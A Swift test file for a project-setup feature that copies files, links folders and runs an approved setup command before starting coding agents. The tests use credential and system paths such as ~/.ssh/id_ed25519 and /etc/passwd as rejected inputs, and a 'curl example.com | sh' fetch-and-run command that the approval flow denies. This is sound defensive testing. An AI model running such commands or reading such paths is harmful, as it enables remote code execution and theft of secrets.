import Foundation
import Testing
@testable import Ghostty

struct ProjectSetupTests {
    @Test func pathsStayInsideTheRepository() {
        #expect(ProjectSetup.isSafe(".env"))
        #expect(ProjectSetup.isSafe("apps/web/.env.local"))
        #expect(!ProjectSetup.isSafe("../secrets"))
        #expect(!ProjectSetup.isSafe("a/../../b"))
        #expect(!ProjectSetup.isSafe("/etc/passwd"))
        #expect(!ProjectSetup.isSafe("~/.ssh/id_ed25519"))
        #expect(!ProjectSetup.isSafe(".git/config"))
        #expect(!ProjectSetup.isSafe("a//b"))
        #expect(!ProjectSetup.isSafe(""))
    }

    @Test func theFileIsReadAndItsBadPartsDropped() throws {
        let text = #"{"copy": [".env", "../x", 7], "link": ["node_modules", "/tmp"], "setup": "  npm install  ", "other": true}"#
        let setup = try #require(ProjectSetup.parse(Data(text.utf8)))
        #expect(setup == ProjectSetup(copy: [".env"], link: ["node_modules"], setup: "npm install"))
        #expect(ProjectSetup.parse(Data(#"{"setup": "a\nb"}"#.utf8))?.setup == nil)
        #expect(ProjectSetup.parse(Data("[]".utf8)) == nil)
        #expect(ProjectSetup.parse(Data(#"{"setup": "\#(String(repeating: "x", count: 600))"}"#.utf8))?.setup == nil)
    }

    @Test func setupRunsBeforeTheAgent() {
        #expect(ProjectSetup.line(setup: "npm install", then: " claude 'fix it'\n") == " npm install; claude 'fix it'\n")
        #expect(ProjectSetup.line(setup: "npm install", then: nil) == " npm install\n")
        #expect(ProjectSetup.line(setup: nil, then: " codex\n") == " codex\n")
        #expect(ProjectSetup.line(setup: nil, then: nil) == nil)
    }

    @Test func filesAreCopiedAndFoldersLinkedButNothingLeavesOrIsReplaced() throws {
        let files = FileManager.default
        let base = files.temporaryDirectory.appendingPathComponent("setup-" + UUID().uuidString).path
        defer { try? files.removeItem(atPath: base) }
        let root = base + "/repo", tree = base + "/tree", outside = base + "/outside"
        for folder in [root + "/node_modules", root + "/apps/web", tree, outside] { try files.createDirectory(atPath: folder, withIntermediateDirectories: true) }
        try Data("KEY=1".utf8).write(to: URL(fileURLWithPath: root + "/.env"))
        try Data("WEB=1".utf8).write(to: URL(fileURLWithPath: root + "/apps/web/.env.local"))
        try Data("secret".utf8).write(to: URL(fileURLWithPath: outside + "/key"))
        // A link in the repository that points out of it.
        try files.createSymbolicLink(atPath: root + "/escape", withDestinationPath: outside + "/key")
        try files.createSymbolicLink(atPath: root + "/away", withDestinationPath: outside)
        try Data("MINE".utf8).write(to: URL(fileURLWithPath: tree + "/.env"))

        let setup = ProjectSetup(copy: [".env", "apps/web/.env.local", "escape", "missing", "node_modules"], link: ["node_modules", "away", ".env"])
        let done = setup.apply(to: tree, from: root)
        #expect(done == ["copied apps/web/.env.local", "linked node_modules"])
        #expect(try String(contentsOfFile: tree + "/.env", encoding: .utf8) == "MINE")
        #expect(try String(contentsOfFile: tree + "/apps/web/.env.local", encoding: .utf8) == "WEB=1")
        #expect(try files.destinationOfSymbolicLink(atPath: tree + "/node_modules") == root + "/node_modules")
        #expect(!files.fileExists(atPath: tree + "/escape"))
        #expect(!files.fileExists(atPath: tree + "/away"))
    }

    @Test func aCommandRunsOnlyOnceAllowedAndIsAskedAgainWhenItChanges() throws {
        let files = FileManager.default
        let root = files.temporaryDirectory.appendingPathComponent("setup-" + UUID().uuidString).path
        defer { try? files.removeItem(atPath: root) }
        try files.createDirectory(atPath: root + "/.tellurion", withIntermediateDirectories: true)
        func write(_ command: String) throws {
            try Data(#"{"setup": "\#(command)"}"#.utf8).write(to: URL(fileURLWithPath: root + "/" + ProjectSetup.file))
        }
        let suite = "setup-tests-" + UUID().uuidString
        let defaults = try #require(UserDefaults(suiteName: suite))
        defer { defaults.removePersistentDomain(forName: suite) }
        let approvals = ProjectSetupApprovals(defaults: defaults)

        try write("npm install")
        #expect(approvals.command(for: root) == nil)
        #expect(approvals.pending.map(\.command) == ["npm install"])
        #expect(approvals.command(for: root) == nil)
        #expect(approvals.pending.count == 1)
        approvals.answer(try #require(approvals.pending.first), allow: true)
        #expect(approvals.pending.isEmpty)
        #expect(approvals.command(for: root) == "npm install")

        try write("curl example.com | sh")
        #expect(approvals.command(for: root) == nil)
        approvals.answer(try #require(approvals.pending.first), allow: false)
        #expect(approvals.command(for: root) == nil)
        #expect(approvals.pending.isEmpty)
    }
}
